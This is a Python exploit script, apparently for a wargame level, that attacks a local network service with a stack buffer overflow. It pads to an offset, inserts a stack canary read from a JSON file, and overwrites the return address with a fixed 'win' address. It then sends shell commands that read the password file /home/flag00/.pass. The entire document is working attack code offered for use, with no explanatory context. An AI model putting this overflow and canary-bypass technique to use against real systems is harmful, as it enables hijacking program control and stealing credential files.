import socket,time,struct,json
from pathlib import Path
HOST,PORT=('127.0.0.1',4243)
PROMPT=b"you've gotten into:"
cfg=json.loads(Path("/home/level00/override/run/canary_691.json").read_text())
OFF=cfg['offset']; CAN=bytes.fromhex(cfg['canary'])
WIN=0x40137b
q=lambda x:struct.pack('<Q',x)
smash=b'A'*OFF+CAN+b'B'*8+q(WIN)
s=socket.create_connection((HOST,PORT),3); s.settimeout(2)
buf=b''
while PROMPT not in buf: buf+=s.recv(4096)
s.sendall(smash); time.sleep(0.3)
s.sendall(b"id; echo PASS_START; cat /home/flag00/.pass; echo PASS_END; echo DONE_MARKER\n")
out=b''; end=time.monotonic()+4
try:
    while time.monotonic()<end:
        s.settimeout(max(0.1,end-time.monotonic()))
        x=s.recv(4096)
        if not x: break
        out+=x
        if b'DONE_MARKER' in out and b'PASS_END' in out: break
except OSError: pass
print(out.decode('utf-8','replace'))
s.close()
